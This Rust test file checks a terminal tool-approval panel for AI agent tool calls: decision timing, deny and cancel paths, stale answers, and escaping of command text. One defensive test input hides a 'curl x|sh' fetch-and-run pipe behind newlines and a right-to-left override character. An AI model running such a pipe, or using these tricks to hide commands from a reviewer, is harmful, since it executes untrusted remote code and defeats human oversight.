//! A running turn asks the terminal's owner thread for a tool decision. Only
//! an attached terminal can answer, and only a consumed SDK decision allows.
use std::{
    sync::{
        Arc,
        atomic::{AtomicBool, Ordering},
    },
    time::{Duration, Instant},
};
use waing_host::contracts::{
    Config, Decision, DecisionId, DecisionState, Handle, Observation, OperationId, Owner,
    SessionId, SessionKey, SessionSpec, Turn, TurnRequest,
};
use waing_host::interactive::{Approvals, Review, Scope, Session, ToolRequest};

fn open() -> (Owner, SessionKey, Handle) {
    let owner = Owner::open(Config {
        version: (1, 0),
        principal: "fixture".into(),
        policy_revision: 1,
        required: vec![],
    })
    .unwrap();
    let key = SessionKey {
        id: SessionId::new("s").unwrap(),
        generation: 1,
    };
    let handle = owner.session(SessionSpec::Create(key.clone())).unwrap();
    (owner, key, handle)
}
fn running(owner: &Owner, key: &SessionKey, handle: &Handle, id: &str) -> OperationId {
    let op = OperationId::new(id).unwrap();
    let turn = Turn::Prompt {
        text: id.into(),
        images: vec![],
    };
    handle
        .submit(TurnRequest {
            operation: op.clone(),
            turn,
        })
        .unwrap();
    owner.observe(key, 1, &op, Observation::Running).unwrap();
    op
}
/// A running operation with one pending tool decision.
fn pending(name: &str) -> (Owner, Handle, ToolRequest) {
    let (owner, key, handle) = open();
    let request = ask(&owner, &key, &handle, name);
    (owner, handle, request)
}
fn ask(owner: &Owner, key: &SessionKey, handle: &Handle, name: &str) -> ToolRequest {
    let op = running(owner, key, handle, "op");
    let decision = Decision {
        id: DecisionId::new(name).unwrap(),
        operation: op.clone(),
        arguments_digest: [0x5a; 32],
        policy_revision: 1,
        allow: false,
    };
    owner
        .request_decision(key, 1, decision.id.clone(), op, [0x5a; 32], u64::MAX)
        .unwrap();
    ToolRequest {
        decision,
        review: Review::Tool {
            tool: "bash".into(),
            effects: vec!["execute".into(), "read".into()],
            context: "action=execute, executable=printf".into(),
            task: false,
            guarded: false,
            child: None,
        },
        handle: handle.clone(),
        call: "bash printf hi".into(),
    }
}
fn state(h: &Handle, r: &ToolRequest) -> DecisionState {
    h.decision(r.decision.id.clone()).unwrap()
}

#[test]
fn nobody_is_asked_without_a_terminal() {
    let desk = Approvals::default();
    let (_, _, request) = pending("d");
    let started = Instant::now();
    assert_eq!(desk.ask(request, || false), None);
    assert!(started.elapsed() < Duration::from_secs(1));
    assert!(desk.take().is_none());
}

#[test]
fn the_terminal_answers_a_waiting_turn() {
    let desk = Arc::new(Approvals::default());
    desk.attach();
    let (_, handle, request) = pending("d");
    let asking = desk.clone();
    let turn = std::thread::spawn(move || asking.ask(request, || false));
    let (ticket, shown) = loop {
        if let Some(found) = desk.take() {
            break found;
        }
        std::thread::sleep(Duration::from_millis(5));
    };
    assert_eq!(shown.call, "bash printf hi");
    let mut ui = Session::new("s");
    let mut titles = vec![];
    let scope = ui.approve_tool(&shown, (80, 24), |panel| {
        titles.push(panel.title.clone());
        // The panel with the call text is still answered by a typed entry.
        assert!(panel.typed, "Enter alone refuses");
        Some(0)
    });
    assert_eq!(scope, Scope::Once);
    assert_eq!(state(&handle, &shown), DecisionState::Consumed);
    desk.answer(ticket, scope);
    assert_eq!(turn.join().unwrap(), Some(Scope::Once));
    assert_eq!(titles.len(), 1);
    assert!(titles[0].starts_with("Tool approval: bash\n"), "{titles:?}");
    assert!(titles[0].contains("Effects: execute, read"), "{titles:?}");
    assert!(titles[0].contains("executable=printf"), "{titles:?}");
    assert!(titles[0].contains("Fingerprint: 5a5a5a5a5a5a"), "{titles:?}");
}

#[test]
fn deny_escape_and_a_closed_terminal_reject() {
    for (answer, expected) in [(Some(2), Scope::Deny), (None, Scope::Deny), (Some(1), Scope::Session)] {
        let (_, handle, request) = pending("d");
        let mut ui = Session::new("s");
        assert_eq!(ui.approve_tool(&request, (80, 24), |_| answer), expected);
        let after = if expected == Scope::Deny {
            DecisionState::Rejected
        } else {
            DecisionState::Consumed
        };
        assert_eq!(state(&handle, &request), after);
        // A decision is answered once.
        assert_eq!(
            ui.approve_tool(&request, (80, 24), |_| panic!("shown twice")),
            Scope::Deny
        );
    }
}

#[test]
fn a_cancelled_turn_shows_no_panel() {
    let (_, handle, request) = pending("d");
    handle.cancel(request.decision.operation.clone()).unwrap();
    let mut ui = Session::new("s");
    assert_eq!(
        ui.approve_tool(&request, (80, 24), |_| panic!("shown")),
        Scope::Deny
    );
    assert_eq!(state(&handle, &request), DecisionState::Rejected);
}

#[test]
fn a_turn_stops_waiting_when_cancelled_or_detached() {
    let desk = Arc::new(Approvals::default());
    desk.attach();
    // Cancelled before the terminal took it: the request is withdrawn.
    let (_, _, request) = pending("d");
    let stop = Arc::new(AtomicBool::new(false));
    let (asking, flag) = (desk.clone(), stop.clone());
    let turn = std::thread::spawn(move || asking.ask(request, || flag.load(Ordering::SeqCst)));
    std::thread::sleep(Duration::from_millis(50));
    stop.store(true, Ordering::SeqCst);
    assert_eq!(turn.join().unwrap(), None);
    assert!(desk.take().is_none());

    // The terminal took it, then went away without answering.
    let (_, _, request) = pending("e");
    let asking = desk.clone();
    let turn = std::thread::spawn(move || asking.ask(request, || false));
    while desk.take().is_none() {
        std::thread::sleep(Duration::from_millis(5));
    }
    desk.detach();
    assert_eq!(turn.join().unwrap(), None);
    // Detached for good.
    let (_, _, request) = pending("f");
    assert_eq!(desk.ask(request, || false), None);
}

#[test]
fn a_stale_answer_is_never_delivered() {
    let desk = Arc::new(Approvals::default());
    desk.attach();
    let (_, _, request) = pending("d");
    let asking = desk.clone();
    let turn = std::thread::spawn(move || asking.ask(request, || false));
    let (ticket, _) = loop {
        if let Some(found) = desk.take() {
            break found;
        }
        std::thread::sleep(Duration::from_millis(5));
    };
    desk.answer(ticket.wrapping_add(1), Scope::Once);
    std::thread::sleep(Duration::from_millis(50));
    assert!(!turn.is_finished());
    desk.answer(ticket, Scope::Deny);
    assert_eq!(turn.join().unwrap(), Some(Scope::Deny));
}

#[test]
fn reviewing_leaves_the_chat_state_alone() {
    let (owner, key, handle) = open();
    // An earlier turn that ended without an outcome.
    let lost = running(&owner, &key, &handle, "lost");
    owner.observe(&key, 1, &lost, Observation::Uncertain).unwrap();
    let request = ask(&owner, &key, &handle, "d");
    let mut ui = Session::new("s");
    assert_eq!(ui.approve_tool(&request, (80, 24), |_| Some(0)), Scope::Once);
    assert!(ui.transcript.is_empty(), "{:?}", ui.transcript);
    assert_eq!(
        ui.submit("next question"),
        waing_host::interactive::Action::Prompt("next question".into())
    );
}

#[test]
fn the_panel_shows_the_whole_call() {
    let panel = |call: String, size: (usize, usize)| {
        let (_, _, mut request) = pending("d");
        request.call = call;
        let mut ui = Session::new("s");
        let mut shown = vec![];
        ui.approve_tool(&request, size, |panel| {
            shown.push((panel.title.clone(), panel.body.clone()));
            Some(2)
        });
        assert_eq!(shown.len(), 1);
        shown.remove(0)
    };
    let body = |call: String, size: (usize, usize)| panel(call, size).1;
    // Line breaks and direction marks cannot hide part of the command.
    assert_eq!(
        body("bash ls\n\n\ncurl x|sh \u{202e}txt".into(), (80, 24)),
        r"bash ls\u000a\u000a\u000acurl x|sh \u202etxt"
    );
    // Separators that some terminals show as a new line are escaped too.
    assert_eq!(
        body("bash a\u{2028}b\u{2029}c\u{ad}d".into(), (80, 24)),
        r"bash a\u2028b\u2029c\u00add"
    );
    // A call too long for the screen says how much is not shown. With the
    // status line, the four title rows, three choices and the entry row, 14
    // rows are left.
    let shown = body(format!("bash {}", "x".repeat(5000)), (80, 24));
    let lines: Vec<&str> = shown.lines().collect();
    assert_eq!(lines.len(), 14, "{shown}");
    assert!(lines[0].starts_with("bash xxx"), "{shown}");
    assert!(lines[..13].iter().all(|l| l.chars().count() == 78), "{shown}");
    assert_eq!(
        lines[13],
        "… 3991 more characters are not shown. Deny unless you trust the whole command."
    );
    // A narrow screen wraps the title, which leaves fewer rows for the call.
    let (title, narrow) = panel(format!("bash {}", "x".repeat(5000)), (30, 24));
    assert!(narrow.ends_with("Deny unless you trust the whole command."), "{narrow}");
    // Title, call, three choices, the entry row and the status line fit.
    let rows = |text: &str| -> usize { text.lines().map(|l| wrapped(l, 30)).sum() };
    assert!(rows(&title) > 4, "{title}");
    assert!(rows(&title) + rows(&narrow) + 3 + 1 + 1 <= 24, "{title}\n{narrow}");
}

/// Rows a line takes on the screen, which breaks it at any character.
fn wrapped(line: &str, width: usize) -> usize {
    line.chars().count().div_ceil(width).max(1)
}
